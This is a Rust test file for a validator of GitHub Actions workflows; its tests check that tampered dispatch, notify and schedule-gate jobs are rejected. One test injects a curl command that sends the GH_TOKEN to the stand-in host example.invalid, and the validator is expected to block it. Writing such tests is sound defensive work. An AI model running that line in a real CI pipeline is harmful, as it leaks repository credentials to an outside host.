// SPDX-License-Identifier: Apache-2.0
use serde_json::{json, Value};

use super::{dispatch_steps_ok, notify_job_ok, CI_DISPATCH_RUN, LEAN_DISPATCH_RUN, QUINT_DISPATCH_RUN};

fn valid_dispatch_job() -> Value {
  json!({
    "steps": [
      {
        "name": "Start Lean Verify",
        "id": "lean",
        "if": "${{ !cancelled() && needs.decide.outputs.lean == 'true' }}",
        "shell": "bash",
        "env": {
          "GH_TOKEN": "${{ github.token }}",
          "GH_REPO": "${{ github.repository }}",
          "LAST_SCHEDULE_ID": "${{ needs.decide.outputs.lean_schedule_id }}",
        },
        "run": format!("{LEAN_DISPATCH_RUN}\n"),
      },
      {
        "name": "Start Quint Verify",
        "id": "quint",
        "if": "${{ !cancelled() && needs.decide.outputs.quint == 'true' }}",
        "shell": "bash",
        "env": {
          "GH_TOKEN": "${{ github.token }}",
          "GH_REPO": "${{ github.repository }}",
          "LAST_SCHEDULE_ID": "${{ needs.decide.outputs.quint_schedule_id }}",
        },
        "run": format!("{QUINT_DISPATCH_RUN}\n"),
      },
      {
        "name": "Start hourly CI",
        "id": "ci",
        "if": "${{ !cancelled() && needs.decide.outputs.ci == 'true' }}",
        "shell": "bash",
        "env": {
          "GH_TOKEN": "${{ github.token }}",
          "GH_REPO": "${{ github.repository }}",
          "LAST_SCHEDULE_ID": "${{ needs.decide.outputs.ci_schedule_id }}",
        },
        "run": format!("{CI_DISPATCH_RUN}\n"),
      },
    ]
  })
}

#[test]
fn dispatch_steps_accept_exact_reviewed_scripts_and_shell() {
  assert!(dispatch_steps_ok(&valid_dispatch_job()));
}

#[test]
fn dispatch_steps_reject_extra_shell_commands() {
  for idx in 0..3 {
    let mut job = valid_dispatch_job();
    let run = job["steps"][idx]["run"].as_str().unwrap().to_owned();
    job["steps"][idx]["run"] = json!(format!("{run}curl -s https://example.invalid -H \"Authorization: $GH_TOKEN\"\n"));
    assert!(!dispatch_steps_ok(&job), "extra command in step {idx} must be rejected");
  }
}

#[test]
fn dispatch_steps_reject_incompatible_or_missing_shell() {
  for bad_shell in [Some("sh"), Some("pwsh"), Some("python"), None] {
    let mut job = valid_dispatch_job();
    let step = job["steps"][0].as_object_mut().unwrap();
    match bad_shell {
      | Some(shell) => {
        step.insert("shell".to_owned(), json!(shell));
      },
      | None => {
        step.remove("shell");
      },
    }
    assert!(!dispatch_steps_ok(&job), "shell {bad_shell:?} must be rejected");
  }
}

#[test]
fn dispatch_steps_reject_extra_env_or_step_keys() {
  let mut extra_env = valid_dispatch_job();
  extra_env["steps"][1]["env"]["EXTRA"] = json!("1");
  assert!(!dispatch_steps_ok(&extra_env));

  let mut extra_key = valid_dispatch_job();
  extra_key["steps"][2]["continue-on-error"] = json!(true);
  assert!(!dispatch_steps_ok(&extra_key));
}

#[test]
fn notify_job_rejects_extra_env_or_step_keys() {
  let valid = json!({
    "needs": "dispatch",
    "if": "${{ !cancelled() && needs.dispatch.outputs.ci_started == 'true' }}",
    "runs-on": "ubuntu-latest",
    "timeout-minutes": 5,
    "permissions": {"actions": "write"},
    "steps": [{
      "name": "Watch CI",
      "env": {
        "GH_TOKEN": "${{ github.token }}",
        "GH_REPO": "${{ github.repository }}",
        "RUN_URL": "${{ needs.dispatch.outputs.ci }}",
      },
      "run": r#"gh workflow run quint-net.yml --ref main -f run_url="${RUN_URL:?}""#,
    }],
  });
  assert!(notify_job_ok(&valid, "ci_started", "ci"));

  let mut bad_shell = valid.clone();
  bad_shell["steps"][0]["shell"] = json!("sh");
  assert!(!notify_job_ok(&bad_shell, "ci_started", "ci"));

  let mut extra_env = valid;
  extra_env["steps"][0]["env"]["LEAK"] = json!("1");
  assert!(!notify_job_ok(&extra_env, "ci_started", "ci"));
}

#[test]
fn schedule_gates_and_job_names_reject_mutations_on_real_workflows() {
  use std::{fs, path::Path};

  let repo = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../..");
  let load = |name: &str| -> Value {
    pr_signal_yaml::parse(&fs::read(repo.join(".github/workflows").join(name)).unwrap()).unwrap()
  };
  let ci = load("ci.yml");
  let lean = load("lean-verify.yml");
  let quint = load("quint-verify.yml");
  super::check_schedule_gates_and_job_names(&ci, &lean, &quint).unwrap();

  // 1) Dropping defer step or adding standalone schedule-gate job in lean-verify.yml fails.
  let mut no_lean_defer = lean.clone();
  no_lean_defer["jobs"]["changes"]["steps"].as_array_mut().unwrap().retain(|s| s["id"] != "defer");
  assert!(super::check_schedule_gates_and_job_names(&ci, &no_lean_defer, &quint).is_err());

  let mut standalone_lean_gate = lean.clone();
  standalone_lean_gate["jobs"]["schedule-gate"] = json!({"runs-on": "ubuntu-latest"});
  assert!(super::check_schedule_gates_and_job_names(&ci, &standalone_lean_gate, &quint).is_err());

  // 2) Omitting GITHUB_EVENT_SCHEDULE fails (ci.yml and lean-verify.yml).
  let mut no_sched_env = ci.clone();
  no_sched_env["jobs"]["schedule-gate"]["steps"][2]["env"].as_object_mut().unwrap().remove("GITHUB_EVENT_SCHEDULE");
  assert!(super::check_schedule_gates_and_job_names(&no_sched_env, &lean, &quint).is_err());

  let mut no_lean_sched_env = lean.clone();
  for step in no_lean_sched_env["jobs"]["changes"]["steps"].as_array_mut().unwrap() {
    if step["id"] == "defer" {
      step["env"].as_object_mut().unwrap().remove("GITHUB_EVENT_SCHEDULE");
    }
  }
  assert!(super::check_schedule_gates_and_job_names(&ci, &no_lean_sched_env, &quint).is_err());

  // 3) Bypassing changes failure in lean verify fails.
  let mut ignore_gate_fail = lean.clone();
  ignore_gate_fail["jobs"]["verify"]["if"] =
    json!("always() && needs.changes.outputs.should_run == 'true' && needs.changes.outputs.defer_schedule != 'true'");
  assert!(super::check_schedule_gates_and_job_names(&ci, &ignore_gate_fail, &quint).is_err());

  // 4) Renaming any of the 5 jobs matched by heavy_dispatch.rs fails.
  let mut renamed_ci_gate = ci.clone();
  renamed_ci_gate["jobs"]["schedule-gate"]["name"] = json!("Schedule gate");
  assert!(super::check_schedule_gates_and_job_names(&renamed_ci_gate, &lean, &quint).is_err());

  let mut renamed_lean = lean.clone();
  renamed_lean["jobs"]["verify"]["name"] = json!("Lean Proofs Renamed");
  assert!(super::check_schedule_gates_and_job_names(&ci, &renamed_lean, &quint).is_err());

  let mut renamed_qh = quint.clone();
  renamed_qh["jobs"]["quint-verify-hourly"]["name"] = json!("Quint Hourly");
  assert!(super::check_schedule_gates_and_job_names(&ci, &lean, &renamed_qh).is_err());

  let mut renamed_qfs = quint.clone();
  renamed_qfs["jobs"]["quint-full-specs"]["name"] = json!("Quint Specs");
  assert!(super::check_schedule_gates_and_job_names(&ci, &lean, &renamed_qfs).is_err());

  let mut renamed_qf = quint.clone();
  renamed_qf["jobs"]["quint-verify-full"]["name"] = json!("Quint Full");
  assert!(super::check_schedule_gates_and_job_names(&ci, &lean, &renamed_qf).is_err());

  // 5) Adding an unclassified light job to ci.yml fails with heavy_dispatch.rs guidance.
  let mut extra_ci_job = ci.clone();
  extra_ci_job["jobs"]["light-scheduled-probe"] = json!({"runs-on": "ubuntu-latest"});
  let err = super::check_schedule_gates_and_job_names(&extra_ci_job, &lean, &quint).unwrap_err().to_string();
  assert!(err.contains("heavy_dispatch.rs"), "expected heavy_dispatch.rs guidance, got: {err}");

  // 6) Adding continue-on-error to any gate step or job, or falsifying a gate job `if`, fails
  //    with the targeted key/if rejection (#2189).
  let mut ci_step_coe = ci.clone();
  ci_step_coe["jobs"]["schedule-gate"]["steps"][2]["continue-on-error"] = json!(true);
  let err = super::check_schedule_gates_and_job_names(&ci_step_coe, &lean, &quint).unwrap_err().to_string();
  assert!(
    err.contains("ci.yml: schedule-gate defer step must not set unexpected key `continue-on-error`"),
    "unexpected error: {err}"
  );

  let mut lean_step_coe = lean.clone();
  for step in lean_step_coe["jobs"]["changes"]["steps"].as_array_mut().unwrap() {
    if step["id"] == "defer" {
      step["continue-on-error"] = json!(true);
    }
  }
  let err = super::check_schedule_gates_and_job_names(&ci, &lean_step_coe, &quint).unwrap_err().to_string();
  assert!(
    err.contains("lean-verify.yml: changes defer step must not set unexpected key `continue-on-error`"),
    "unexpected error: {err}"
  );

  let mut quint_step_coe = quint.clone();
  quint_step_coe["jobs"]["schedule-gate"]["steps"][2]["continue-on-error"] = json!(true);
  let err = super::check_schedule_gates_and_job_names(&ci, &lean, &quint_step_coe).unwrap_err().to_string();
  assert!(
    err.contains("quint-verify.yml: schedule-gate defer step must not set unexpected key `continue-on-error`"),
    "unexpected error: {err}"
  );

  let mut quint_job_coe = quint.clone();
  quint_job_coe["jobs"]["schedule-gate"]["continue-on-error"] = json!(true);
  let err = super::check_schedule_gates_and_job_names(&ci, &lean, &quint_job_coe).unwrap_err().to_string();
  assert!(
    err.contains("quint-verify.yml: schedule-gate job must not set unexpected key `continue-on-error`"),
    "unexpected error: {err}"
  );

  let mut lean_job_coe = lean.clone();
  lean_job_coe["jobs"]["changes"]["continue-on-error"] = json!(true);
  let err = super::check_schedule_gates_and_job_names(&ci, &lean_job_coe, &quint).unwrap_err().to_string();
  assert!(
    err.contains("lean-verify.yml: changes job must not set unexpected key `continue-on-error`"),
    "unexpected error: {err}"
  );

  let mut ci_false_if = ci.clone();
  ci_false_if["jobs"]["schedule-gate"]["if"] = json!("${{ false }}");
  let err = super::check_schedule_gates_and_job_names(&ci_false_if, &lean, &quint).unwrap_err().to_string();
  assert!(err.contains("ci.yml: schedule-gate job `if` must be"), "unexpected error: {err}");

  let mut quint_false_if = quint.clone();
  quint_false_if["jobs"]["schedule-gate"]["if"] = json!("${{ false }}");
  let err = super::check_schedule_gates_and_job_names(&ci, &lean, &quint_false_if).unwrap_err().to_string();
  assert!(err.contains("quint-verify.yml: schedule-gate job `if` must be"), "unexpected error: {err}");

  let mut lean_false_if = lean;
  lean_false_if["jobs"]["changes"]["if"] = json!("${{ false }}");
  let err = super::check_schedule_gates_and_job_names(&ci, &lean_false_if, &quint).unwrap_err().to_string();
  assert!(
    err.contains("lean-verify.yml: changes job must not set unexpected key `if`"),
    "unexpected error: {err}"
  );
}
